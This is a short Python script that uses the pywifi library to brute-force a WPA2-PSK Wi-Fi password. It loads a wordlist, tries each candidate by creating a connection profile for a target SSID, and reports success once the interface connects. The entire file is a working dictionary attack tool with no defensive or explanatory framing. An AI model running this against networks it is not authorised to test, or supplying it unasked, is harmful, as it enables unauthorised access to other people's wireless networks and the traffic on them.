import pywifi
from pywifi import const
import time

def crack_wifi(ssid, wordlist_path):
    wifi = pywifi.PyWiFi()
    # On some laptops, [0] might be Ethernet. We should check.
    iface = wifi.interfaces()[0] 
    
    print(f"\n[*] Target SSID: {ssid}")
    
    with open(wordlist_path, 'r') as words:
        for password in words:
            password = password.strip()
            if len(password) < 8: continue
            
            print(f"[*] Testing: {password}       ", end='\r')
            
            iface.disconnect()
            while iface.status() == const.IFACE_CONNECTED:
                pass # Wait for full disconnection

            profile = pywifi.Profile()
            profile.ssid = ssid
            profile.auth = const.AUTH_ALG_OPEN
            profile.akm.append(const.AKM_TYPE_WPA2PSK)
            profile.cipher = const.CIPHER_TYPE_CCMP
            profile.key = password
            
            iface.remove_all_network_profiles()
            tmp_profile = iface.add_network_profile(profile)
            
            iface.connect(tmp_profile)
            
            # --- THE OPTIMIZED WAIT TIMER ---
            # We check the status every second for up to 5 seconds
            for i in range(5):
                time.sleep(1)
                if iface.status() == const.IFACE_CONNECTED:
                    print(f"\n[+] SUCCESS! Password found: {password}")
                    return password
            # --------------------------------
                
    print("\n[-] Dictionary exhausted. No match found.")
    return None